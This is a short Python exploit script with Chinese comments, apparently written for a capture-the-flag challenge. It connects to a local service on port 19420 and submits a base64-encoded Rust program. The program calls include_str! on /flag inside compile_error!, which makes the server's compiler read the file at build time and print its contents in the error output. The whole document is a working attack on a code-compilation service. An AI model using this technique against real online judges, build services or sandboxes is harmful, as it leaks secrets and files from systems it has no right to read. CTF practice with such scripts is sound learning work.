import socket
import time
import base64

# 1. 连接配置 (确保端口正确)
HOST = '127.0.0.1'
PORT = 19420

# 2. 新的 Payload：编译时攻击
# 我们不需要 main 函数里写任何逻辑，直接用宏在全局或者 main 里触发编译错误
rust_source = r"""
fn main() {
    // 核心原理：
    // 1. include_str!("/flag") -> 在编译阶段读取 /flag 文件内容
    // 2. compile_error!(...)   -> 让编译器报错，并把内容打印出来
    compile_error!(include_str!("/flag"));
}
"""

# 3. Base64 编码
encoded_payload = base64.b64encode(rust_source.encode()).decode()

try:
    print(f"[*] 正在连接 {HOST}:{PORT} ...")
    s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
    s.connect((HOST, PORT))
    print("[+] 连接成功！")

    # 4. 读取欢迎语
    time.sleep(1)
    print(s.recv(8192).decode(errors='ignore'))

    # 5. 发送 Payload
    print(f"[*] 正在发送编译时攻击 Payload...")
    s.sendall(encoded_payload.encode() + b'\n')

    # 6. 等待编译器报错 (Flag 就在报错信息里！)
    print("[*] 等待 rustc 编译输出...\n" + "="*40)
    while True:
        data = s.recv(4096)
        if not data: break
        print(data.decode(errors='ignore'), end='')

except Exception as e:
    print(f"\n[-] 发生错误: {e}")
finally:
    s.close()